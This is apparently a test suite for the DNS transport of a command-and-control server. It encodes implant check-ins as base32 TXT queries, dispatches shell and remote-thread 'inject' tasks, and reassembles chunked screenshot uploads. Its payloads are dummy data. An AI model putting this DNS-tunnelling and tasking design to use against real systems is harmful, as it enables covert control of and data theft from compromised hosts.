require "./spec_helper"
require "./wire_frames"

# Spec-local DNS wire helpers: a base32 codec mirror (RFC 4648 lowercase,
# unpadded), a query builder that splits data into <= 63-char labels the
# way the implant does, and a response parser. Together they cross-check
# the wire format against server/src/dns.cr.

DNS_B32 = "abcdefghijklmnopqrstuvwxyz234567"

def dns_b32_encode(src : Bytes) : String
  String.build do |io|
    bitbuf = 0_u32
    bitcount = 0
    src.each do |byte|
      bitbuf = (bitbuf << 8) | byte.to_u32
      bitcount += 8
      while bitcount >= 5
        io << DNS_B32[(bitbuf >> (bitcount - 5)) & 0x1F]
        bitcount -= 5
      end
    end
    if bitcount > 0
      io << DNS_B32[(bitbuf << (5 - bitcount)) & 0x1F]
    end
  end
end

def dns_b32_decode(chars : String) : Bytes
  decoded = Bytes.new(chars.size)
  o = 0
  bitbuf = 0_u32
  bitcount = 0
  chars.each_char do |c|
    v =
      case c
      when 'a'..'z' then c.ord - 97
      when 'A'..'Z' then c.ord - 65
      when '2'..'7' then c.ord - 50 + 26
      else               0
      end
    bitbuf = (bitbuf << 5) | v.to_u32
    bitcount += 5
    if bitcount >= 8
      decoded[o] = ((bitbuf >> (bitcount - 8)) & 0xFF).to_u8
      o += 1
      bitcount -= 8
    end
  end
  decoded[0, o]
end

# Builds a check-in query datagram: <sid>.<seq>[.<data labels>].<zone>,
# QTYPE=TXT. *data* is split into <= DNS_LABEL_MAX-char labels exactly
# like the implant.
def dns_query(sid : String, seq : String, data : String, zone : String,
              tid : UInt16 = 0x4242_u16) : Bytes
  io = IO::Memory.new
  io.write_bytes(tid, IO::ByteFormat::BigEndian)
  io.write_bytes(0x0100_u16, IO::ByteFormat::BigEndian) # flags: RD=1, query
  io.write_bytes(1_u16, IO::ByteFormat::BigEndian)      # QDCOUNT=1
  3.times { io.write_bytes(0_u16, IO::ByteFormat::BigEndian) } # AN/NS/ARCOUNT
  label = ->(text : String) {
    io.write_byte(text.bytesize.to_u8)
    io << text
  }
  label.call(sid)
  label.call(seq)
  offset = 0
  while offset < data.size
    take = Math.min(Halite::DNS_LABEL_MAX, data.size - offset)
    label.call(data[offset, take])
    offset += take
  end
  zone.split('.').each { |part| label.call(part) }
  io.write_byte(0_u8) # root label
  io.write_bytes(16_u16, IO::ByteFormat::BigEndian) # QTYPE=TXT
  io.write_bytes(1_u16, IO::ByteFormat::BigEndian)  # QCLASS=IN
  io.to_slice
end

# Extracts the first TXT answer's character string from a reply datagram
# ("" for an empty TXT record). Verifies the QR bit and the tid.
def dns_reply_txt(reply : Bytes, tid : UInt16) : String
  (reply[2] & 0x80_u8).should_not eq 0_u8
  ((reply[0].to_u16 << 8) | reply[1].to_u16).should eq tid
  skip_name = ->(p : Int32) {
    loop do
      len = reply[p].to_i
      p += 1
      if len == 0
        break
      elsif (len & 0xC0) != 0
        p += 1 # second byte of the compression pointer
        break
      end
      p += len
    end
    p
  }
  pos = skip_name.call(12) # question qname
  pos += 4                 # QTYPE + QCLASS
  pos = skip_name.call(pos) # answer name (compression pointer)
  pos += 8                 # TYPE + CLASS + TTL
  rdlen = (reply[pos].to_u16 << 8) | reply[pos + 1].to_u16
  pos += 2
  return "" if rdlen == 0
  slen = reply[pos].to_i
  String.new(reply[pos + 1, Math.min(slen, rdlen - 1)])
end

# Drains the hub events that piled up in *channel* (the WebSocket client
# fiber delivers asynchronously): races each receive against a short timer
# and returns once the window passes with nothing queued.
def dns_drain_events(channel : Channel(String),
                     window = 200.milliseconds) : Array(JSON::Any)
  events = [] of JSON::Any
  loop do
    timer = Channel(Nil).new
    spawn do
      sleep window
      timer.send(nil)
    end
    select
    when msg = channel.receive
      events << JSON.parse(msg)
    when timer.receive
      return events
    end
  end
end

# Connects a WebSocket event client and yields the channel its messages
# land on (the api_spec handshake pattern). Callers drain with
# dns_drain_events after triggering their events.
def dns_ws_client : {Channel(String), HTTP::WebSocket}
  channel = Channel(String).new
  ws = HTTP::WebSocket.new(
    URI.parse("ws://127.0.0.1:#{Halite::TEST_PORT}/api/v1/ws?token=#{Halite::TEST_TOKEN}"))
  ws.on_message { |message| channel.send(message) }
  spawn { ws.run }
  # Let the handshake finish before triggering events.
  sleep 250.milliseconds
  {channel, ws}
end

# Runs one full check-in exchange the way the implant does: the encoded
# frame body goes out as full chunks plus one short/empty marker query (lock
# step, empty TXT replies are ACKs), the marker's reply carries response
# chunk 0 (fast path) and later chunks are fetched until one comes back
# short/empty. Returns the decoded (binary) response frame body.
#
# *announce_agent* mirrors the implant's upload-progress announcement: a
# "pu<total>" query carrying the agent id, sent before the first chunk when
# the request spans enough packets for progress to matter.
def dns_exchange(listener_id : String, remote : String, sid : String, body : Bytes,
                 zone : String, tid : UInt16 = 0x4242_u16,
                 announce_agent : String? = nil) : Bytes
  stream = dns_b32_encode(body)
  received = String.new
  n_queries = stream.size // Halite::DNS_CHUNK_MAX + 1
  if (agent = announce_agent) && n_queries >= Halite::DNS_PROGRESS_MIN
    Halite.handle_datagram(
      dns_query(sid, "pu#{n_queries}", agent, zone, tid), remote, listener_id)
  end
  fetch_from = 0
  (0...n_queries).each do |i|
    off = i * Halite::DNS_CHUNK_MAX
    data = stream[off, Math.min(Halite::DNS_CHUNK_MAX, stream.size - off)]
    reply = Halite.handle_datagram(dns_query(sid, i.to_s, data, zone, tid),
      remote, listener_id).not_nil!
    txt = dns_reply_txt(reply, tid)
    received += txt
    fetch_from = txt.empty? ? 0 : 1 if i == n_queries - 1
  end
  k = fetch_from
  while true
    reply = Halite.handle_datagram(dns_query(sid, "f#{k}", "", zone, tid),
      remote, listener_id).not_nil!
    txt = dns_reply_txt(reply, tid)
    received += txt
    break if txt.size < Halite::DNS_CHUNK_MAX
    k += 1
  end
  dns_b32_decode(received)
end

describe "DNS transport" do
  it "reassembles a chunked check-in and returns a chunked response" do
    listener = Halite.store.create_listener("spec-dns-ex", "127.0.0.1", 39_330,
      kind: "dns", domain: "ex.example")
    agent = Halite.provision_agent("dns-ex", listener.id)

    # A body over 118 raw bytes needs several request chunks (189 encoded
    # chars carry 118 raw bytes); the exchange reassembles them all. The
    # padding rides a long hostname in the identity block.
    body = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("x" * 200)}))
    dns_b32_encode(body).size.should be > Halite::DNS_CHUNK_MAX

    response = dns_exchange(listener.id, "10.1.0.1", "ex01", body, "ex.example")
    info = Halite::Wire.parse_checkin_reply(response)
    info.sleep.should eq 30
    info.jitter.should eq 20
    info.tasks.should be_empty
  end

  it "dispatches tasks within the byte budget across multiple response chunks" do
    listener = Halite.store.create_listener("spec-dns-tasks", "127.0.0.1", 39_331,
      kind: "dns", domain: "tasks.example")
    agent = Halite.provision_agent("dns-tasks", listener.id)

    # Three ~590-byte tasks: against the 1536-byte DNS budget the first
    # always goes, the second fits, the third would overflow and stays
    # queued for a later check-in.
    big = JSON::Any.new({"command" => JSON::Any.new("y" * 400)})
    3.times { Halite.store.create_task(agent.id, "shell", big) }

    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    response = dns_exchange(listener.id, "10.1.0.2", "tk01", body, "tasks.example")
    info = Halite::Wire.parse_checkin_reply(response)
    info.tasks.size.should eq 2
    info.tasks.each do |rec|
      parse_task_record(rec).type.should eq "shell"
    end
    Halite.store.agent(agent.id).not_nil!.pending_tasks.should eq 1

    # The response outgrew one chunk, so the exchange had to fetch it.
    response.size.should be > Halite::DNS_CHUNK_MAX
  end

  it "delivers an inject-sized task in a single exchange" do
    listener = Halite.store.create_listener("spec-dns-inject", "127.0.0.1", 39_336,
      kind: "dns", domain: "inject.example")
    agent = Halite.provision_agent("dns-inject", listener.id)

    # An inject task carries the whole PIC blob (~60 KB) as raw TK_DATA.
    # That response frame used to overflow the implant's old 2048-byte
    # cap and abort the exchange mid-fetch, stranding the task
    # 'dispatched' forever; the raised DNS_MAX_RESPONSE (kept in sync
    # with implant/src/dns.c) lets the whole task ride one exchange.
    blob = Bytes.new(60_000) { |i| ((i * 7) % 251).to_u8 }
    args = JSON::Any.new({
      "method"   => JSON::Any.new("createremotethread"),
      "pid"      => JSON::Any.new(4242_i64),
      "data_b64" => JSON::Any.new(Base64.strict_encode(blob)),
    })
    task = Halite.store.create_task(agent.id, "inject", args).not_nil!

    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    response = dns_exchange(listener.id, "10.1.0.8", "ij01", body, "inject.example")
    # The full response must fit the implant's per-exchange response cap
    # (it aborts the exchange past it)...
    response.size.should be < Halite::DNS_MAX_RESPONSE
    # ...and it still outgrows the old 2048-byte cap (~3292 base32
    # chars): this is exactly the exchange that used to abort.
    dns_b32_encode(response).size.should be > 3_300

    info = Halite::Wire.parse_checkin_reply(response)
    info.tasks.size.should eq 1
    rec = parse_task_record(info.tasks.first)
    rec.id.should eq task.id
    rec.type.should eq "inject"
    rec.path.should eq "createremotethread"
    rec.pid.should eq 4242_u32
    rec.data.should eq blob
  end

  it "requeues a stale dispatched task on the next check-in" do
    listener = Halite.store.create_listener("spec-dns-requeue", "127.0.0.1", 39_337,
      kind: "dns", domain: "requeue.example")
    agent = Halite.provision_agent("dns-requeue", listener.id)
    shell_task = ->(name : String) {
      Halite.store.create_task(agent.id, "shell",
        JSON::Any.new({"command" => JSON::Any.new("echo #{name}")})).not_nil!
    }
    stale     = shell_task.call("stale")     # aged, nothing in flight
    fresh     = shell_task.call("fresh")     # recent: stays dispatched
    uploading = shell_task.call("uploading") # aged, but an upload is in flight
    reported  = shell_task.call("reported")  # aged, result already recorded

    # First check-in dispatches everything; imagine its response was lost
    # on the wire (the implant never saw the tasks).
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    dns_exchange(listener.id, "10.1.0.8", "rq01", body, "requeue.example")
    Halite.store.list_tasks(agent.id).each do |t|
      t.status.should eq "dispatched"
    end

    # 'reported' finished but its result never acked its way out of the
    # dispatched state in this scenario: force the state a partial
    # delivery leaves behind (result row present, row still dispatched).
    Halite.store.record_result(reported.id, agent.id, "done", 0_i64, "", "", nil)
    Halite.store.db.exec("UPDATE tasks SET status = 'dispatched' WHERE id = ?", reported.id)
    # 'uploading' has a chunked result upload in flight (excluded).
    Halite.store.upload_save(agent.id, uploading.id, 1_000_i64, Bytes.new(100))
    # Age the three past the STALE_DISPATCH horizon; 'fresh' stays recent.
    aged = (Time.utc - (Halite::Store::STALE_DISPATCH + 1.minute)).to_rfc3339
    [stale.id, uploading.id, reported.id].each do |id|
      Halite.store.db.exec("UPDATE tasks SET dispatched_at = ? WHERE id = ?", aged, id)
    end

    # The next check-in requeues ONLY the stale task without a result and
    # without an upload in flight: 'stale' rides again, the others hold.
    response = dns_exchange(listener.id, "10.1.0.8", "rq02", body, "requeue.example")
    info = Halite::Wire.parse_checkin_reply(response)
    info.tasks.size.should eq 1
    parse_task_record(info.tasks.first).id.should eq stale.id
    # All four are dispatched again or still: nothing was dropped.
    tasks = Halite.store.list_tasks(agent.id)
    tasks.size.should eq 4
    tasks.each { |t| t.status.should eq "dispatched" }
    # 'stale' was re-dispatched (fresh timestamp); 'fresh' kept its
    # original one; the excluded pair kept the aged stamp we set.
    tasks.find { |t| t.id == stale.id }.not_nil!.dispatched_at.should_not eq aged
    tasks.find { |t| t.id == fresh.id }.not_nil!.dispatched_at.should_not eq aged
    [uploading, reported].each do |t|
      tasks.find { |x| x.id == t.id }.not_nil!.dispatched_at.should eq aged
    end
  end

  it "self-heals a lost marker reply through the fetch phase" do
    listener = Halite.store.create_listener("spec-dns-heal", "127.0.0.1", 39_332,
      kind: "dns", domain: "heal.example")
    agent = Halite.provision_agent("dns-heal", listener.id)

    # Small body: one query carries the whole request and is the marker;
    # its reply carries the whole (single-chunk) response.
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    stream = dns_b32_encode(body)
    stream.size.should be < Halite::DNS_CHUNK_MAX
    sid, tid = "hl01", 0x5151_u16

    reply = Halite.handle_datagram(dns_query(sid, "0", stream, "heal.example", tid),
      "10.1.0.3", listener.id).not_nil!
    chunk0 = dns_reply_txt(reply, tid)
    chunk0.should_not be_empty

    # The implant missed that reply and retried the marker query: the
    # finished session answers empty...
    reply = Halite.handle_datagram(dns_query(sid, "0", stream, "heal.example", tid),
      "10.1.0.3", listener.id).not_nil!
    dns_reply_txt(reply, tid).should eq ""

    # ...and fetching chunk 0 recovers the response.
    reply = Halite.handle_datagram(dns_query(sid, "f0", "", "heal.example", tid),
      "10.1.0.3", listener.id).not_nil!
    dns_b32_decode(dns_reply_txt(reply, tid)).should eq dns_b32_decode(chunk0)
  end

  it "dedupes a retransmitted request chunk instead of double-appending it" do
    listener = Halite.store.create_listener("spec-dns-dedupe", "127.0.0.1", 39_334,
      kind: "dns", domain: "dedupe.example")
    agent = Halite.provision_agent("dns-dedupe", listener.id)

    # A body needing two request chunks: one full chunk + a short marker.
    body = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("x" * 200)}))
    stream = dns_b32_encode(body)
    stream.size.should be > Halite::DNS_CHUNK_MAX
    sid, tid = "dp01", 0x6262_u16
    chunk0 = stream[0, Halite::DNS_CHUNK_MAX]
    marker = stream[Halite::DNS_CHUNK_MAX..]

    # Chunk 0 folds in; its (empty) ACK reply goes missing on the wire...
    reply = Halite.handle_datagram(dns_query(sid, "0", chunk0, "dedupe.example", tid),
      "10.1.0.5", listener.id).not_nil!
    dns_reply_txt(reply, tid).should eq ""

    # ...so the implant retransmits the SAME chunk. The server must answer
    # it again WITHOUT folding it in a second time — a double-appended
    # chunk would decode the body to garbage.
    reply = Halite.handle_datagram(dns_query(sid, "0", chunk0, "dedupe.example", tid),
      "10.1.0.5", listener.id).not_nil!
    dns_reply_txt(reply, tid).should eq ""

    # The marker completes the request with the body intact: a clean
    # check-in response (a corrupt body would earn the 400 envelope).
    reply = Halite.handle_datagram(dns_query(sid, "1", marker, "dedupe.example", tid),
      "10.1.0.5", listener.id).not_nil!
    txt = dns_reply_txt(reply, tid)
    txt.should_not be_empty
    info = Halite::Wire.parse_checkin_reply(dns_b32_decode(txt))
    info.sleep.should eq 30
    info.jitter.should eq 20
    info.tasks.should be_empty
  end

  it "reassembles a chunked result upload across check-ins" do
    listener = Halite.store.create_listener("spec-dns-upload", "127.0.0.1", 39_335,
      kind: "dns", domain: "upload.example")
    agent = Halite.provision_agent("dns-upload", listener.id)
    task = Halite.store.create_task(agent.id, "screenshot",
      JSON::Any.new({} of String => JSON::Any)).not_nil!

    # A screenshot-sized result: the serialized RES_* record is ~9 KB —
    # over the 8192-byte DNS request cap — so the implant sends it as
    # slices of the raw record bytes.
    capture = Base64.strict_encode("s" * 9_000)
    result_json = JSON.parse(%({"task_id":#{task.id},"status":"done","exit_code":0,"data_b64":"#{capture}"}))
    res_record = spec_result_tlv(result_json)
    total = res_record.bytesize
    total.should be > 8192
    cut1 = 4_000
    cut2 = 6_000
    # One exchange per slice; returns the parsed response frame.
    exchange_slice = ->(sid : String, tid : UInt16, upload_task_id : Int64,
                        from : Int32, to : Int32) {
      body = implant_checkin_body(agent_id: agent.id, key: agent.key,
        upload: {upload_task_id, from.to_i64, total.to_i64, res_record[from, to - from]})
      response = dns_exchange(listener.id, "10.1.0.6", sid, body, "upload.example", tid)
      Halite::Wire.parse_checkin_reply(response)
    }
    received_ack = Halite::Wire::ACK_STATUS_RECEIVED
    complete_ack = Halite::Wire::ACK_STATUS_COMPLETE

    # Slice 1 lands: the server holds 400 bytes, upload not complete.
    ack = exchange_slice.call("up01", 0x7570_u16, task.id, 0, cut1).acks.first
    ack.task_id.should eq task.id
    ack.received.should eq cut1
    ack.status.should eq received_ack

    # Slice 1 retransmitted (its ACK went missing): offset 0 restarts the
    # upload, so the bytes are NOT doubled.
    ack = exchange_slice.call("up02", 0x7571_u16, task.id, 0, cut1).acks.first
    ack.received.should eq cut1
    ack.status.should eq received_ack

    # Slice 2 at the right offset folds in...
    ack = exchange_slice.call("up03", 0x7572_u16, task.id, cut1, cut2).acks.first
    ack.received.should eq cut2
    ack.status.should eq received_ack

    # ...and a retransmission of it must NOT double-append (offset is
    # already behind the server's position).
    ack = exchange_slice.call("up04", 0x7573_u16, task.id, cut1, cut2).acks.first
    ack.received.should eq cut2
    ack.status.should eq received_ack

    # A slice arriving AHEAD of the server's position is a gap: the ack's
    # `received` tells the implant where to resume from.
    ack = exchange_slice.call("up05", 0x7574_u16, task.id, cut2 + 50, total).acks.first
    ack.received.should eq cut2
    ack.status.should eq received_ack

    # The final slice at the correct offset completes the upload: the task
    # is recorded done with the FULL result, byte-identical.
    ack = exchange_slice.call("up06", 0x7575_u16, task.id, cut2, total).acks.first
    ack.received.should eq total
    ack.status.should eq complete_ack

    # The completed session is RETAINED until the next upload replaces it:
    # retransmitting the final slice (its `complete` ack was lost) must
    # re-ack completion WITHOUT re-appending or re-ingesting.
    ack = exchange_slice.call("up07", 0x7576_u16, task.id, cut2, total).acks.first
    ack.received.should eq total
    ack.status.should eq complete_ack
    Halite.store.upload_state(agent.id).not_nil!.data.bytesize.should eq total

    # A new upload (offset 0, different task) REPLACES the retained
    # session — the implant always begins a new upload at byte zero, so
    # this also covers a plain implant restart mid-upload.
    task2 = Halite.store.create_task(agent.id, "shell",
      JSON::Any.new({} of String => JSON::Any)).not_nil!
    ack = exchange_slice.call("up08", 0x7577_u16, task2.id, 0, cut1).acks.first
    ack.task_id.should eq task2.id
    ack.received.should eq cut1
    ack.status.should eq received_ack

    stored = Halite.store.result_for_task(task.id).not_nil!
    stored.data_b64.should eq capture
  end

  it "streams upload progress events while a multi-packet request uploads" do
    listener = Halite.store.create_listener("spec-dns-prog-up", "127.0.0.1", 39_338,
      kind: "dns", domain: "progup.example")
    agent = Halite.provision_agent("dns-prog-up", listener.id)

    channel, ws = dns_ws_client

    # A ~2 KB identity block spans ~18 request packets: past the
    # DNS_PROGRESS_MIN threshold, so the exchange announces a packet total
    # up front and the server streams one progress event per packet (the
    # throttle step clamps to 1 at this size).
    body = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("x" * 2000)}))
    n_queries = dns_b32_encode(body).size // Halite::DNS_CHUNK_MAX + 1
    n_queries.should be >= 3

    dns_exchange(listener.id, "10.2.0.1", "pg01", body, "progup.example",
      announce_agent: agent.id)
    events = dns_drain_events(channel)
      .select { |e| e["type"]?.try &.as_s? == "dns_progress" }
    ws.close

    events.should_not be_empty
    events.each do |e|
      e["direction"].as_s.should eq "upload"
      e["agent_id"].as_s.should eq agent.id
      e["total"].as_i64.should eq n_queries.to_i64
    end
    dones = events.map { |e| e["done"].as_i64 }
    dones.should eq dones.sort # strictly advancing, one line per checkpoint
    # The final packet (the end marker) always reports 100%.
    dones.last.should eq n_queries.to_i64
  end

  it "streams fetch progress events while an inject-sized response downloads" do
    listener = Halite.store.create_listener("spec-dns-prog-fetch", "127.0.0.1",
      39_339, kind: "dns", domain: "progfetch.example")
    agent = Halite.provision_agent("dns-prog-fetch", listener.id)

    # An inject-sized response: the whole ~60 KB PIC blob rides one
    # exchange, fetched in ~520 chunks.
    blob = Bytes.new(60_000) { |i| ((i * 7) % 251).to_u8 }
    args = JSON::Any.new({
      "method"   => JSON::Any.new("createremotethread"),
      "pid"      => JSON::Any.new(4242_i64),
      "data_b64" => JSON::Any.new(Base64.strict_encode(blob)),
    })
    Halite.store.create_task(agent.id, "inject", args)

    channel, ws = dns_ws_client

    # No announcement: the request is a routine single-packet check-in.
    # Fetch attribution comes from the processed check-in instead
    # (CheckinReply#agent_id stored on the session at the end marker).
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    response = dns_exchange(listener.id, "10.2.0.2", "pf01", body,
      "progfetch.example")

    events = dns_drain_events(channel)
      .select { |e| e["type"]?.try &.as_s? == "dns_progress" }
    ws.close

    # The server chunked the response itself, so the packet total is
    # exactly the chunk count it serves: ceil(chars/189), plus the empty
    # terminator chunk when the char count is an exact multiple.
    chars = dns_b32_encode(response).size
    expected_total = (chars + Halite::DNS_CHUNK_MAX - 1) // Halite::DNS_CHUNK_MAX
    expected_total += 1 if chars % Halite::DNS_CHUNK_MAX == 0
    expected_total.should be > 100

    events.should_not be_empty
    # ~20 checkpoints, not one per chunk
    events.size.should be >= 15
    events.size.should be <= 30
    events.each do |e|
      e["direction"].as_s.should eq "fetch"
      e["agent_id"].as_s.should eq agent.id
      e["total"].as_i64.should eq expected_total.to_i64
    end
    dones = events.map { |e| e["done"].as_i64 }
    dones.should eq dones.sort
    dones.last.should eq expected_total.to_i64 # the final chunk hits 100%
  end

  it "ignores malformed and foreign datagrams" do
    listener = Halite.store.create_listener("spec-dns-zone", "127.0.0.1", 39_333,
      kind: "dns", domain: "zone.example")
    tid = 0x6161_u16

    # Wrong zone suffix, truncated datagram, unknown listener.
    Halite.handle_datagram(dns_query("fg01", "0", "aaaa", "other.example", tid),
      "10.1.0.4", listener.id).should be_nil
    Halite.handle_datagram(Bytes.new(4), "10.1.0.4", listener.id).should be_nil
    Halite.handle_datagram(dns_query("fg01", "0", "aaaa", "zone.example", tid),
      "10.1.0.4", "deadbeefdeadbeef").should be_nil

    # A fetch before the request completes has nothing to serve yet, and
    # an incomplete (full-size) data chunk only earns the empty ACK.
    agent = Halite.provision_agent("dns-early", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("x" * 200)}))
    stream = dns_b32_encode(body)
    reply = Halite.handle_datagram(dns_query("ea01", "0", stream[0, Halite::DNS_CHUNK_MAX],
      "zone.example", tid), "10.1.0.4", listener.id).not_nil!
    dns_reply_txt(reply, tid).should eq ""
    reply = Halite.handle_datagram(dns_query("ea01", "f0", "", "zone.example", tid),
      "10.1.0.4", listener.id).not_nil!
    dns_reply_txt(reply, tid).should eq ""
  end

  it "answers real UDP datagrams on a dns listener" do
    client = api_client
    headers = auth_headers
    port = Halite::TEST_DNS_PORT

    # Creating the listener over the API binds its UDP socket; the whole
    # record (kind + domain) rides the response.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-udp","host":"127.0.0.1","port":#{port},"sleep":45,"jitter":10,"kind":"dns","domain":"udp.example"}))
    response.status_code.should eq 201
    listener = JSON.parse(response.body)["listener"]
    listener_id = listener["id"].as_s
    listener["kind"].as_s.should eq "dns"
    listener["domain"].as_s.should eq "udp.example"
    listener["listening"].as_bool.should be_true

    agent = Halite.provision_agent("dns-udp", listener_id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    stream = dns_b32_encode(body)

    udp = UDPSocket.new
    udp.bind("127.0.0.1", 0)
    udp.read_timeout = 2.seconds
    begin
      tid = 0x7171_u16
      udp.send(dns_query("ud01", "0", stream, "udp.example", tid),
        Socket::IPAddress.new("127.0.0.1", port))
      buf = Bytes.new(1500)
      size, _remote = udp.receive(buf)
      reply = dns_reply_txt(buf[0, size], tid)
      reply.empty?.should be_false
    ensure
      udp.close
    end

    response = client.delete("/api/v1/listeners/#{listener_id}", headers)
    response.status_code.should eq 200
  end

  it "validates dns listener kind and domain" do
    client = api_client
    headers = auth_headers
    port = Halite::TEST_DNS_PORT2

    # dns requires a domain; the charset is letters/digits/dot/dash.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-nodom","host":"127.0.0.1","port":#{port},"kind":"dns"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-bad","host":"127.0.0.1","port":#{port},"kind":"dns","domain":"bad domain!"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-kind","host":"127.0.0.1","port":#{port},"kind":"quic"}))
    response.status_code.should eq 400

    # A valid dns listener binds its UDP socket.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-ok","host":"127.0.0.1","port":#{port},"kind":"dns","domain":"ok.example"}))
    response.status_code.should eq 201
    listener = JSON.parse(response.body)["listener"]
    listener_id = listener["id"].as_s
    listener["kind"].as_s.should eq "dns"
    listener["domain"].as_s.should eq "ok.example"
    listener["listening"].as_bool.should be_true

    # Switching back to http keeps the stored domain (still valid), and a
    # bad PATCH value is rejected without touching the row.
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"kind":"http"}))
    response.status_code.should eq 200
    JSON.parse(response.body)["listener"]["kind"].as_s.should eq "http"
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"domain":"bad_domain!"}))
    response.status_code.should eq 400
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"kind":"dns"}))
    response.status_code.should eq 200

    client.delete("/api/v1/listeners/#{listener_id}", headers).status_code.should eq 200
  end
end

def api_client
  HTTP::Client.new("127.0.0.1", port: Halite::TEST_PORT, tls: false)
end

def auth_headers
  HTTP::Headers{"Authorization" => "Bearer #{Halite::TEST_TOKEN}", "Content-Type" => "application/json"}
end